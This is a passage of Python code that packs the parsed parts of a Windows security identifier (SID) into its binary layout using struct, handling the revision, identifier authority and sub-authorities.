    revision = int(parts[1])
    identifier_authority = int(parts[2])
    sub_authorities = [int(x) for x in parts[3:]]

    # Pack the SID
    sid = struct.pack("<BB", revision, len(sub_authorities))

    # Identifier authority is 6 bytes, big-endian
    sid += struct.pack(">Q", identifier_authority)[2:]  # Take last 6 bytes

    # Sub-authorities are 4 bytes each, little-endian
    for sa in sub_authorities:
        sid += struct.pack("<I", sa)

    return sid
